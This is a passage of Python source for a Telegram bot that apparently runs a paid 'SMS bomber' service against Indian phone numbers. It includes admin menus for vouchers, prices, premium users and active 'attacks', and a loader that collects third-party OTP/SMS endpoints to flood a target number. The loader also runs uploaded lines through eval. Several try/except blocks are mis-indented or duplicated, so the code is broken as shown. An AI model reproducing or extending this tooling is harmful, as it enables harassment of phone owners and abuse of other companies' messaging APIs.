            "🎟 <b>VOUCHER MANAGER</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"Total: <b>{len(vouchers)}</b>\nActive: <b>{active}</b>"
        )
        rows = [
            [InlineKeyboardButton("➕ Generate", callback_data="adm_gen_voucher")],
            [InlineKeyboardButton("📋 List All", callback_data="adm_list_vouchers")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    elif data == "adm_gen_voucher":
        bomber.user_states[user_id] = {"step": "admin_gen_voucher"}
        await query.edit_message_text(
            "➕ <b>GENERATE VOUCHER</b>\n"
            "Send: <code>coins uses [days]</code>\n"
            "Example: <code>100 5 7</code>",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Vouchers", callback_data="adm_vouchers")]]),
            parse_mode="HTML")

    elif data == "adm_list_vouchers":
        vouchers = bomber.db.list_vouchers()
        if not vouchers:
            text = "📋 <b>NO VOUCHERS</b>"
        else:
            lines = ["📋 <b>VOUCHERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
            for v in vouchers[:20]:
                exp = "Never"
                if v["expiry_date"]:
                    try:
                        exp = datetime.fromisoformat(v["expiry_date"]).strftime("%Y-%m-%d")
                    except Exception:
                        pass
                st = "✅" if int(v["uses_left"] or 0) > 0 else "❌"
                lines.append(f"{st} <code>{v['code']}</code> | {v['coins']}c | {v['uses_left']}u | exp:{exp}")
            if len(vouchers) > 20:
                lines.append(f"<i>…and {len(vouchers) - 20} more</i>")
            text = "\n".join(lines)
        await query.edit_message_text(
            text,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Vouchers", callback_data="adm_vouchers")]]),
            parse_mode="HTML")

    elif data == "adm_give_coins":
        bomber.user_states[user_id] = {"step": "admin_give_coins"}
        await query.edit_message_text(
            "🪙 <b>GIVE COINS</b>\nSend: <code>&lt;user_id&gt; &lt;amount&gt;</code>",
            reply_markup=back, parse_mode="HTML")

    elif data == "adm_prices":
        p = configured_prices()
        text = (
            "💰 <b>PRICE SETTINGS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"• 10 Days: <b>{p['10']}</b>\n"
            f"• 30 Days: <b>{p['30']}</b>\n"
            f"• 365 Days: <b>{p['365']}</b>\n"
            f"• Bot Source: <b>{p['bot_src']}</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Tap ✏️ to edit."
        )
        rows = [
            [InlineKeyboardButton(f"✏️ 10d ({p['10']})", callback_data="price_edit_10"),
             InlineKeyboardButton(f"✏️ 30d ({p['30']})", callback_data="price_edit_30")],
            [InlineKeyboardButton(f"✏️ 365d ({p['365']})", callback_data="price_edit_365"),
             InlineKeyboardButton(f"✏️ Bot Src ({p['bot_src']})", callback_data="price_edit_bot_src")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    elif data.startswith("price_edit_"):
        key = data.split("price_edit_", 1)[1]
        bomber.user_states[user_id] = {"step": "admin_price_edit", "key": key}
        await query.edit_message_text(
            f"✏️ Send the new price for <b>{key}</b>:",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Prices", callback_data="adm_prices")]]),
            parse_mode="HTML")

    elif data == "adm_maint":
        cur = maintenance_on()
        rows = [
            [InlineKeyboardButton("🔴 Turn ON (block users)", callback_data="maint_on")],
            [InlineKeyboardButton("🟢 Turn OFF (notify users)", callback_data="maint_off")],
            [InlineKeyboardButton("✏️ Edit message", callback_data="maint_edit")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(
            f"🔧 <b>MAINTENANCE MODE</b>\nCurrent: <b>{'🔴 ON' if cur else '🟢 OFF'}</b>",
            reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    elif data == "maint_on":
        bomber.db.set_setting("maintenance_mode", "on")
        await query.edit_message_text(
            "🔴 <b>Maintenance ON</b> — non-admins are now blocked.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️ Maintenance", callback_data="adm_maint")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]),
            parse_mode="HTML")

    elif data == "maint_off":
        bomber.db.set_setting("maintenance_mode", "off")
        await query.edit_message_text(
            "🟢 <b>Maintenance OFF</b> — broadcasting back-online to users…",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️ Maintenance", callback_data="adm_maint")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]),
            parse_mode="HTML")
        asyncio.create_task(_broadcast_back_online(context))

    elif data == "maint_edit":
        bomber.user_states[user_id] = {"step": "admin_maint_msg"}
        await query.edit_message_text(
            "✏️ Send the new maintenance message (HTML supported):\n"
            f"<i>Current:</i>\n<code>{bomber.db.get_setting('maintenance_msg', '')[:200]}</code>",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Maintenance", callback_data="adm_maint")]]),
            parse_mode="HTML")

    # ---- Download menu ------------------------------------------------
    elif data == "adm_download_db":
        rows = [
            [InlineKeyboardButton("📊 Main DB (users, settings, etc.)", callback_data="adm_dl_main_db")],
            [InlineKeyboardButton("🔌 API DB (apis_data.json)", callback_data="adm_dl_api_db")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(
            "📄 <b>SELECT DATABASE TO DOWNLOAD</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "• <b>Main DB</b>: users, premium, settings, coins, vouchers, channels, logs\n"
            "• <b>API DB</b>: API pool configuration (apis_data.json)\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Both are delivered as a well-formatted <b>.txt</b> file.",
            reply_markup=InlineKeyboardMarkup(rows),
            parse_mode="HTML",
        )

    elif data == "adm_dl_main_db":
        await query.edit_message_text("📄 Generating main DB snapshot…")
        try:
            await _send_main_db_txt(user_id, context)
            await query.edit_message_text(
                "✅ <b>Main DB snapshot sent above.</b>",
                reply_markup=back, parse_mode="HTML")
        except Exception as e:
            await query.edit_message_text(f"❌ Failed to send main DB: {e}")

    elif data == "adm_dl_api_db":
        await query.edit_message_text("📄 Generating API DB snapshot…")
        try:
            await _send_api_db_txt(user_id, context)
            await query.edit_message_text(
                "✅ <b>API DB snapshot sent above.</b>",
                reply_markup=back, parse_mode="HTML")
        except Exception as e:
            await query.edit_message_text(f"❌ Failed to send API DB: {e}")

    elif data == "adm_backup_now":
        ok, details = hosting.backup_now("chore(db): manual backup from admin panel", force=True)
        api_ok = await _sync_api_file_to_github()
        prefix = "✅" if ok else "❌"
        api_line = "✅ API JSON synced" if api_ok else "⚠️ API JSON not synced"
        await query.edit_message_text(
            f"{prefix} <b>GitHub Backup</b>\n{details}\n{api_line}", reply_markup=back, parse_mode="HTML")

    elif data == "adm_dbinfo":
        await _send_dbinfo(query.edit_message_text)

    # ---- API Manager -------------------------------------------------
    elif data == "adm_api_mgr":
        await _show_api_manager(query, edit=True)

    elif data == "api_view_all":
        apis = api_db.get_all()
        lines = [f"📋 <b>ALL APIs ({len(apis)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
        for i, a in enumerate(apis, 1):
            st = "✅" if a.get("enabled", True) else "❌"
            lines.append(f"{i}. {st} <b>{a.get('name', 'API')}</b> | {a.get('url', '')[:60]}")
        text = "\n".join(lines)
        if len(text) > 4000:
            text = text[:4000] + "\n…<i>truncated</i>"
        await query.edit_message_text(
            text,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]
            ]),
            parse_mode="HTML")

    elif data == "api_del_broken":
        broken = api_db.get_broken()
        if not broken:
            await query.answer("No broken/disabled APIs to delete.", show_alert=True)
            return
        await query.edit_message_text(
            f"🗑 <b>DELETE {len(broken)} BROKEN APIs?</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "This will permanently remove all disabled APIs from apis_data.json.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("✅ Yes, delete all", callback_data="api_del_broken_confirm")],
                [InlineKeyboardButton("❌ Cancel", callback_data="adm_api_mgr")],
            ]),
            parse_mode="HTML")

    elif data == "api_del_broken_confirm":
        broken = api_db.get_broken()
        for a in broken:
            api_db.delete(a["id"])
        bomber.load_apis()
        await query.answer(f"Deleted {len(broken)} broken APIs.", show_alert=True)
        await _show_api_manager(query, edit=True)

    elif data == "api_sync_now":
        await query.edit_message_text("☁️ Syncing APIs to GitHub…")
        ok = await _sync_api_file_to_github()
        if ok:
            await query.edit_message_text(
                "✅ <b>API JSON synced to GitHub.</b>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
                parse_mode="HTML")
        else:
            await query.edit_message_text(
                "❌ <b>Sync failed.</b>\nCheck GitHub credentials in hosting.py / env vars.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
                parse_mode="HTML")

    elif data == "api_check_all":
        await query.edit_message_text("🔍 Testing all APIs (this may take a while)…")
        results = await bomber.check_apis_working()
        ok = sum(1 for r in results if r["ok"])
        fail = len(results) - ok
        await query.edit_message_text(
            f"🔍 <b>API CHECK COMPLETE</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ Working: <b>{ok}</b>\n"
            f"❌ Failed/Disabled: <b>{fail}</b>\n"
            f"Total: <b>{len(results)}</b>\n\n"
            "Broken APIs have been disabled.\n"
            "Use 🗑 Delete Broken to remove them.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🗑 Delete Broken", callback_data="api_del_broken")],
                [InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")],
            ]),
            parse_mode="HTML")

    elif data.startswith("api_del_"):
        api_id = int(data.split("api_del_", 1)[1])
        api_db.delete(api_id)
        bomber.load_apis()
        await query.answer("API deleted.", show_alert=True)
        await _show_api_manager(query, edit=True)

    elif data == "api_upload_help":
        await query.edit_message_text(
            "📤 <b>UPLOAD APIS VIA TXT</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Send a <b>.txt</b> file. Each line is a JSON object:\n\n"
            '<code>{"name":"API1","url":"https://api.com/send?phone={no}","method":"GET"}</code>\n'
            '<code>{"name":"API2","url":"https://api.com/send","method":"POST","body":{"phone":"{no}"}}</code>\n\n'
            "Placeholders: <code>{no}</code>, <code>{cc}</code>, <code>{mobile}</code>\n"
            "Lines starting with <code>#</code> are ignored.\n\n"
            "File can also be a JSON array or <code>{\"apis\":[...]}</code> object.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
            parse_mode="HTML")

    elif data.startswith("adm_stop_attack_"):
        target_uid = int(data.split("adm_stop_attack_", 1)[1])
        if target_uid in bomber.active_attacks:
            await bomber.stop_bombing(target_uid)
            await query.edit_message_text(
                f"🛑 Stopped attack for <code>{target_uid}</code>.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Active Attacks", callback_data="adm_attacks")]]),
                parse_mode="HTML")
        else:
            await query.answer("Already stopped.", show_alert=True)

    elif data.startswith("adm_revoke_vip_"):
        target_uid = int(data.split("adm_revoke_vip_", 1)[1])
        bomber.db.revoke_premium(target_uid)
        await query.answer(f"Revoked VIP from {target_uid}", show_alert=True)
        await _show_premium_list(query)

    elif data.startswith("adm_power_edit_"):
        target_uid = int(data.split("adm_power_edit_", 1)[1])
        bomber.user_states[user_id] = {"step": "admin_edit_powers", "target": target_uid}
        await query.edit_message_text(
            f"⚡ Send allowed power modes for <code>{target_uid}</code>.\n"
            "Comma-separated, e.g. <code>100,200</code> or <code>100,200,300</code>\n"
            "Available: 100, 200, 300",
            reply_markup=back, parse_mode="HTML")

    elif data.startswith("adm_unban_"):
        target_uid = int(data.split("adm_unban_", 1)[1])
        bomber.db.set_ban_status(target_uid, False)
        await query.answer(f"Unbanned {target_uid}", show_alert=True)
        await _show_banned_list(query)

    else:
        # Unknown admin callback — just re-show panel
        await query.edit_message_text(
            "⚠️ Unknown action. Returning to admin panel…",
            reply_markup=back, parse_mode="HTML")


# ==========================================
# 📋 ADMIN SUB-PANELS
# ==========================================
async def _show_active_attacks(query):
    if not bomber.active_attacks:
        await query.edit_message_text(
            "🔥 <b>ACTIVE ATTACKS</b>\n\n✅ No attacks currently running.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return

    lines = [f"🔥 <b>ACTIVE ATTACKS ({len(bomber.active_attacks)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    now = time.time()
    for uid, atk in list(bomber.active_attacks.items()):
        elapsed = int(now - atk["start_time"])
        remaining = max(0, int(atk["expires_at"] - now))

        def fmt(s):
            h = s // 3600
            m = (s % 3600) // 60
            s2 = s % 60
            if h:
                return f"{h}h {m}m {s2}s"
            if m:
                return f"{m}m {s2}s"
            return f"{s2}s"

        uname = f"@{atk['username']}" if atk.get("username") else (atk.get("first_name") or "unknown")
        lines.append("")
        lines.append(f"🎯 <b>+91 {atk['phone']}</b>")
        lines.append(f"👤 {uname} (<code>{uid}</code>)")
        lines.append(f"⏱ Started: <b>{fmt(elapsed)}</b> ago")
        lines.append(f"⌛ Remaining: <b>{fmt(remaining)}</b> / {atk['duration']}m")
        lines.append(f"⚡ Power: <b>{atk['power']}%</b> | ✅{atk['success']} ❌{atk['failed']}")
        rows.append([InlineKeyboardButton(f"🛑 Stop {atk['phone']}", callback_data=f"adm_stop_attack_{uid}")])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])

    text = "\n".join(lines)
    if len(text) > 3900:
        text = text[:3850] + "\n…<i>truncated</i>"
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_premium_list(query):
    users = bomber.db.get_premium_users()
    if not users:
        await query.edit_message_text(
            "💎 <b>PREMIUM USERS</b>\n\nNo active premium users.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return
    lines = [f"💎 <b>PREMIUM USERS ({len(users)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    for u in users[:20]:
        uname = f"@{u['username']}" if u["username"] else "—"
        exp = u["premium_expiry"] or ""
        try:
            exp_str = datetime.fromisoformat(exp).strftime("%m-%d %H:%M")
        except Exception:
            exp_str = str(exp)[:16]
        lines.append(f"• <code>{u['user_id']}</code> {uname} — exp: {exp_str}")
        rows.append([
            InlineKeyboardButton(f"⚡ Powers ({u['user_id']})", callback_data=f"adm_power_edit_{u['user_id']}"),
            InlineKeyboardButton("🗑 Revoke", callback_data=f"adm_revoke_vip_{u['user_id']}"),
        ])
    if len(users) > 20:
        lines.append(f"<i>…and {len(users) - 20} more</i>")
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_banned_list(query):
    users = bomber.db.get_banned_users()
    if not users:
        await query.edit_message_text(
            "🚫 <b>BANNED USERS</b>\n\nNo banned users.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return
    lines = [f"🚫 <b>BANNED USERS ({len(users)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    for u in users[:20]:
        uname = f"@{u['username']}" if u["username"] else (u["first_name"] or "—")
        lines.append(f"• <code>{u['user_id']}</code> {uname}")
        rows.append([InlineKeyboardButton(f"✅ Unban {u['user_id']}", callback_data=f"adm_unban_{u['user_id']}")])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_api_manager(query, edit=False):
    apis = api_db.get_all()
    enabled = len(api_db.get_enabled())
    broken = api_db.get_broken()
    lines = [
        "🔌 <b>API MANAGER</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"📁 File: <code>{API_DATA_FILE}</code>",
        f"☁️ GH path: <code>{_get_api_gh_path()}</code>",
        f"📊 Total: <b>{len(apis)}</b> | ✅ Enabled: <b>{enabled}</b> | ❌ Broken: <b>{len(broken)}</b>",
        "━━━━━━━━━━━━━━━━━━━━",
    ]
    if not apis:
        lines.append("No APIs configured. Upload a .txt file to add some.")
    else:
        for a in apis[:10]:
            st = "✅" if a.get("enabled", True) else "❌"
            lat = f" | {a['last_latency']}ms" if a.get("last_latency") else ""
            status = a.get("last_status") or "unchecked"
            lines.append(f"{st} <b>{a.get('name', 'API')[:30]}</b> | {a.get('method', 'GET')} | {status}{lat}")
        if len(apis) > 10:
            lines.append(f"<i>…and {len(apis) - 10} more</i>")

    rows = []
    for a in apis[:6]:
        st = "✅" if a.get("enabled", True) else "❌"
        rows.append([InlineKeyboardButton(
            f"🗑 Delete {st} {str(a.get('name', 'API'))[:24]}",
            callback_data=f"api_del_{a['id']}"
        )])
    if len(apis) > 6:
        rows.append([InlineKeyboardButton(f"📋 View all ({len(apis)})", callback_data="api_view_all")])

    rows.append([
        InlineKeyboardButton("🔍 Check All", callback_data="api_check_all"),
        InlineKeyboardButton(f"🗑 Delete Broken ({len(broken)})", callback_data="api_del_broken"),
    ])
    rows.append([
        InlineKeyboardButton("☁️ Sync Now", callback_data="api_sync_now"),
        InlineKeyboardButton("📤 Upload Help", callback_data="api_upload_help"),
    ])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])

    text = "\n".join(lines)
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


# ==========================================
# 📤 API DOCUMENT UPLOAD HANDLER (apis.txt)
# ==========================================
def _normalize_placeholders(obj):
    """Recursively replace phone placeholders with {no}."""
    if isinstance(obj, str):
        return (obj
                .replace("{phone}", "{no}")
                .replace("{mobile}", "{no}")
                .replace("{PHONE}", "{no}")
                .replace("{Mobile}", "{no}"))
    if isinstance(obj, dict):
        return {k: _normalize_placeholders(v) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_normalize_placeholders(v) for v in obj]
    return obj


def _fix_double_braces(line):
    """Fix `lambda phone: {{...}}` (invalid Python) → `lambda phone: f'{{...}}'`."""
    return re.sub(
        r'(lambda\s+\w+\s*:\s*)\{\{(.+?)\}\}',
        lambda m: m.group(1) + "f'{{" + m.group(2) + "}}'",
        line,
    )


def _parse_one_api_line(line):
    """Parse one line: JSON object, Python-literal dict (incl. lambda data), or plain URL."""
    safe_globals = {"__builtins__": {}}
    safe_locals = {"true": True, "false": False, "null": None,
                   "True": True, "False": False, "None": None}

    # 1) JSON
    if line.startswith("{"):
        try:
            obj = json.loads(line)
            if isinstance(obj, dict):
                return obj
        except json.JSONDecodeError:
            pass

    # 2) Python literal with {{...}} repaired first
    fixed = _fix_double_braces(line)
    try:
        obj = eval(fixed, safe_globals, safe_locals)
        if isinstance(obj, dict):
            return obj
    except Exception:
        pass

    # 3) Plain Python literal (already valid syntax)
    if fixed != line:
        try:
            obj = eval(line, safe_globals, safe_locals)
            if isinstance(obj, dict):
                return obj
        except Exception:
            pass

    # 4) Plain URL line
    if line.startswith(("http://", "https://")):
        return {"url": line}

    return None


def _as_str(v):
    return v if isinstance(v, str) else ""


def _convert_raw_api_dict(obj: dict) -> dict:
    """Normalize a raw API dict into the format api_db.add(...) expects.
    Safe against functions/lambdas in any field."""
    if not isinstance(obj, dict):
        return {}

    def _resolve_str(val):
        if isinstance(val, str):
            return val.strip()
        if callable(val):
            try:
                res = val("{no}")
                if isinstance(res, str):
                    return res.strip()
            except Exception:
                pass
        return ""

    url = ""
    for key in ("url", "endpoint", "api_url", "api", "link", "target"):
        url = _resolve_str(obj.get(key))
        if url:
            break

    name = _resolve_str(obj.get("name")) or _resolve_str(obj.get("title")) or "API"
    method = (_resolve_str(obj.get("method")) or "GET").upper()

    headers = obj.get("headers")
    if not isinstance(headers, dict):
        headers = None

    body = None
    for key in ("body", "data", "payload", "json"):
        if key in obj:
            val = obj[key]
            if callable(val):
                try:
                    val = val("{no}")
                except Exception:
                    val = None
            if val is not None:
                if isinstance(val, str):
                    try:
                        val = json.loads(val)
                    except Exception:
                        pass
                if isinstance(val, (dict, list, str)):
                    body = val
                    break

    url = url.replace("{phone}", "{no}").replace("{mobile}", "{no}")
    body = _normalize_placeholders(body)

    return {
        "name": name,
        "url": url,
        "method": method,
        "headers": headers,
        "body": body,
    }

def _parse_api_file(text: str):
    """Parse APIs from a text file.

    Supports:
      • Full JSON array  [ {...}, {...} ]
      • Full JSON object {"apis": [ {...}, ... ]}
      • Line-by-line JSON objects  {"name":..., "url":...}
      • Line-by-line Python-dict literals  {'name':..., 'data': lambda phone: {{...}}}
      • Plain URL lines  https://...
      • Comments (#, //) and blank lines ignored

    Returns (list_of_normalized_dicts, list_of_error_strings).
    """
    text = text.strip()

    # ---- Try whole-file JSON first (fast path) ----
    if text.startswith(("[", "{")):
        try:
            data = json.loads(text)
            if isinstance(data, list):
                return [_convert_raw_api_dict(x) for x in data if isinstance(x, dict)], []
            if isinstance(data, dict) and isinstance(data.get("apis"), list):
                return [_convert_raw_api_dict(x) for x in data["apis"] if isinstance(x, dict)], []
            if isinstance(data, dict) and "url" in data:
                return [_convert_raw_api_dict(data)], []
        except json.JSONDecodeError:
            pass  # not whole-file JSON → fall through to per-line

    # ---- Fallback: line-by-line parsing ----
    apis = []
    errors = []
    for i, raw_line in enumerate(text.splitlines(), 1):
        line = raw_line.strip().rstrip(",").strip()
        if not line or line.startswith("#") or line.startswith("//"):
            continue
        obj = _parse_one_api_line(line)
        if obj is None:
            errors.append(f"Line {i}: cannot parse `{line[:50]}…`")
            continue
        try:
    converted = _convert_raw_api_dict(obj)
except Exception as e:
    errors.append(f"Line {i}: convert error — {str(e)[:60]}")
    continue
        if not converted.get("url"):
            errors.append(f"Line {i}: missing url")
            continue
        apis.append(converted)
    return apis, errors


async def handle_api_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle .txt document uploads (apis.txt) from admin."""
    user = update.effective_user
    msg = update.message
    if not user or not msg or not msg.document:
        return
    if not bomber.is_admin(user.id):
        return

    doc = msg.document
    fname = (doc.file_name or "").lower()
    if not fname.endswith(".txt"):
        await msg.reply_text("❌ Only <b>.txt</b> files are accepted for API upload.", parse_mode="HTML")
        return

    status_msg = await msg.reply_text("📥 Downloading file…")

    try:
        file_obj = await context.bot.get_file(doc.file_id)
        raw_bytes = await file_obj.download_as_bytearray()
        text = bytes(raw_bytes).decode("utf-8", errors="ignore")
    except Exception as e:
        await status_msg.edit_text(f"❌ Failed to download file: {e}")
        return

    await status_msg.edit_text("⚙️ Parsing APIs…")

    try:
    api_defs, parse_errors = _parse_api_file(text)
except Exception as e:
    logger.exception("API parse failed")
    await status_msg.edit_text(
        f"❌ <b>Parse crashed</b>\n"
        f"<code>{type(e).__name__}: {str(e)[:200]}</code>",
        parse_mode="HTML",
    )
    return
except Exception as e:
    logger.exception("API parse failed")
    await status_msg.edit_text(
        f"❌ <b>Parse crashed</b>\n"
        f"<code>{type(e).__name__}: {str(e)[:200]}</code>\n"
        "Fix the offending line in apis.txt and upload again.",
        parse_mode="HTML",
    )
    return

    added = 0
    skipped = 0
    for api in api_defs:
        url = api.get("url")
        if not url:
            skipped += 1
            continue
        api_db.add(
            name=api.get("name") or f"API-{api_db._next_id()}",
            url=url,
            method=api.get("method", "GET"),
            headers=api.get("headers"),
            body=api.get("body"),
        )
        added += 1

    bomber.load_apis()
    total = len(api_db.get_all())
    enabled = len(api_db.get_enabled())

    summary = (
        "📤 <b>API UPLOAD COMPLETE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📄 File: <code>{fname}</code>\n"
        f"✅ Added: <b>{added}</b>\n"
        f"⏭ Skipped (no url): <b>{skipped}</b>\n"
        f"⚠️ Parse errors: <b>{len(parse_errors)}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Total APIs: <b>{total}</b> (✅ {enabled} enabled)\n"
        "☁️ Changes auto-synced to GitHub."
    )
    if parse_errors:
        summary += "\n\n<b>Errors:</b>\n" + "\n".join(f"• {e}" for e in parse_errors[:8])
        if len(parse_errors) > 8:
            summary += f"\n<i>…and {len(parse_errors) - 8} more</i>"

    await status_msg.edit_text(summary, parse_mode="HTML")


# ==========================================
# 💬 TEXT / STATE HANDLER
# ==========================================
async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or not update.message:
        return
    text = (update.message.text or "").strip()
    if not text:
        return
    uid = user.id

    # ---- Check state machine first ----
    state = bomber.user_states.get(uid, {})
    step = state.get("step")

    if step == "awaiting_phone":
        await _process_phone_input(update, context, text, state)
        return
    if step == "awaiting_custom_duration":
        await _process_duration_input(update, context, text, state)
        return
    if step == "awaiting_voucher_code":
        await _process_voucher_input(update, context, text)
        return
    if step and step.startswith("admin_"):
        await _process_admin_input(update, context, text, state)
        return

    # ---- Ensure user allowed before handling reply keyboard ----
    if not await ensure_user_allowed(update, context):
        return

    # ---- Reply keyboard button handling ----
    if text == "🚀 Launch Attack":
        await show_attack_menu(update, context)
    elif text == "🛑 Stop Attack":
        msg = await bomber.stop_bombing(uid)
        await update.message.reply_text(msg, parse_mode="HTML")
    elif text == "💎 Premium Plans":
        await show_premium_menu(update, context)
    elif text == "💼 Wallet & Coins":
        await show_wallet_menu(update, context)
    elif text == "👤 Account & Referrals":
        await show_account_info(update, context)
    elif text == "🏓 Ping":
        await ping_cmd(update, context)
    elif text == "🛠 Admin Panel":
        if bomber.is_admin(uid):
            await open_admin_panel(update, context)
        else:
            await update.message.reply_text("🔒 Admin only.")


async def _process_phone_input(update, context, text, state):
    uid = update.effective_user.id
    phone = extract_phone(text)
    if not phone:
        await update.message.reply_text(
            "❌ Invalid number. Send a valid 10-digit Indian mobile number (starts with 6/7/8/9).")
        return
    duration = state.get("duration", NORMAL_DURATION)
    power = state.get("power", "100")
    bomber.user_states.pop(uid, None)

    msg = await bomber.start_bombing(
        user_id=uid, phone=phone, duration=duration, power=power,
        username=update.effective_user.username,
        first_name=update.effective_user.first_name,
    )
    await update.message.reply_text(msg, parse_mode="HTML")


async def _process_duration_input(update, context, text, state):
    uid = update.effective_user.id
    digits = re.sub(r"\D", "", text)
    if not digits:
        await update.message.reply_text("❌ Send a number of minutes.")
        return
    duration = int(digits)
    max_dur = state.get("max", bomber.get_max_duration(uid))
    if duration < 1 or duration > max_dur:
        await update.message.reply_text(f"❌ Duration must be between 1 and {max_dur} minutes.")
        return
    bomber.user_states[uid] = {"step": "awaiting_power", "duration": duration}
    # Show power menu
    fake_update = update
    await show_power_menu(fake_update, context, duration)


async def _process_voucher_input(update, context, text):
    uid = update.effective_user.id
    code = text.strip().upper()
    bomber.user_states.pop(uid, None)
    result = bomber.db.redeem_voucher(code, uid)
    if "error" in result:
        msgs = {"not_found": "❌ Voucher not found.", "expired": "❌ Voucher expired.",
                "used_up": "❌ Voucher used up.", "already_redeemed": "❌ Already redeemed."}
        await update.message.reply_text(msgs.get(result["error"], "❌ Invalid voucher."))
        return
    new_bal = bomber.db.get_coins(uid)
    await update.message.reply_text(
        f"✅ <b>Voucher Redeemed!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 Code: <code>{code}</code>\n"
        f"🪙 Added: <b>+{result['coins']} coins</b>\n"
        f"💰 New Balance: <b>{new_bal} coins</b>",
        parse_mode="HTML",
    )


async def _process_admin_input(update, context, text, state):
    """Handle admin state machine inputs."""
    if not bomber.is_admin(update.effective_user.id):
        return
    uid = update.effective_user.id
    step = state.get("step")

    if step == "admin_toggle_protect":
        phone = extract_phone(text)
        if not phone:
            await update.message.reply_text("❌ Send a valid 10-digit number.")
            return
        if bomber.db.is_number_protected(phone):
            bomber.db.unprotect_number(phone, uid)
            await update.message.reply_text(f"🔓 Unprotected <code>+91 {phone}</code>.", parse_mode="HTML")
        else:
            bomber.db.protect_number(phone, uid, "Protected by Admin")
            await update.message.reply_text(f"🛡 Protected <code>+91 {phone}</code>.", parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_channel_action":
        parts = text.strip().split()
        if not parts:
            return
        action = parts[0].lower()
        if action == "add" and len(parts) >= 2:
            chat_id = parts[1]
            invite_link = parts[2] if len(parts) > 2 else ""
            await _do_add_channel(update.message.reply_text, context, chat_id, invite_link)
        elif action == "remove" and len(parts) >= 2:
            chat_id = parts[1]
            removed = bomber.db.remove_force_channel(chat_id)
            if removed:
                await update.message.reply_text(f"🗑 Removed <code>{chat_id}</code>.", parse_mode="HTML")
            else:
                await update.message.reply_text("ℹ️ Not found.")
        else:
            await update.message.reply_text(
                "❌ Invalid format.\n"
                "Use: <code>add &lt;chat_id|@username&gt; [invite_link]</code>\n"
                "or: <code>remove &lt;chat_id|@username&gt;</code>",
                parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_broadcast_text":
        user_ids = bomber.db.get_all_user_ids()
        sent, failed = 0, 0
        status_msg = await update.message.reply_text(f"📣 Broadcasting to {len(user_ids)} users…")
        for target in user_ids:
            try:
